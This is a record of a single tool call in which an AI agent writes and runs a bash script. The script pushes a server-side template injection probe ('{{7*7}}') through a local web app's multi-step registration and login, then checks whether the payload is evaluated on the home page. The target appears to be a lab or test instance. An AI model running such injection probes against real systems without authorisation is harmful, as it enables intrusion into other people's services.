# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"cat \u003e /tmp/ssti3.sh \u003c\u003c 'EOF'\n#!/bin/bash\nB=http://127.0.0.1:32823\nJ=/tmp/cookies4.txt\nrm -f $J\ntok(){ grep -o 'csrfmiddlewaretoken\" value=\"[^\"]*' \"$1\" | cut -d'\"' -f3; }\ncurl -s -c $J $B/accounts/register/step1/ -o /tmp/b1.html; P=$(tok /tmp/b1.html)\ncurl -s -b $J -c $J -e \"$B/accounts/register/step1/\" --data-urlencode \"csrfmiddlewaretoken=$P\" --data-urlencode 'name={{7*7}}ssti' --data-urlencode 'password=SuperSecurePass123' $B/accounts/register/step1/ -o /dev/null -w \"s1:%{http_code}\\n\"\ncurl -s -b $J -c $J -e \"$B/accounts/register/step1/\" $B/accounts/register/step2/ -o /tmp/b2.html; P2=$(tok /tmp/b2.html); echo \"P2=$P2\"\ncurl -s -b $J -c $J -e \"$B/accounts/register/step2/\" --data-urlencode \"csrfmiddlewaretoken=$P2\" --data-urlencode 'email=ssti2@test.local' $B/accounts/register/step2/ -o /dev/null -w \"s2:%{http_code}\\n\"\ncurl -s -b $J -c $J -e \"$B/accounts/register/step2/\" $B/accounts/register/step3/ -o /tmp/b3.html; P3=$(tok /tmp/b3.html); echo \"P3=$P3\"\ncurl -s -b $J -c $J -e \"$B/accounts/register/step3/\" -d \"csrfmiddlewaretoken=$P3\" $B/accounts/register/step3/ -o /tmp/b3out.html -w \"s3:%{http_code}\\n\"\ngrep -c 'Complete' /tmp/b3out.html\ncurl -s -b $J -c $J -e \"$B/accounts/login/\" $B/accounts/login/ -o /tmp/b4.html; PL=$(tok /tmp/b4.html)\ncurl -s -b $J -c $J -e \"$B/accounts/login/\" --data-urlencode \"csrfmiddlewaretoken=$PL\" --data-urlencode 'username=ssti2@test.local' --data-urlencode 'password=SuperSecurePass123' $B/accounts/login/ -o /dev/null -w \"login:%{http_code}\\n\"\ncurl -s -b $J -c $J -L $B/accounts/home/ -o /tmp/bh.html\ngrep -o 'Welcome, [^\u003c]*' /tmp/bh.html\nexit 0\nEOF\nbash /tmp/ssti3.sh"},"identifier":"ssti_reg_with_premium"}
```

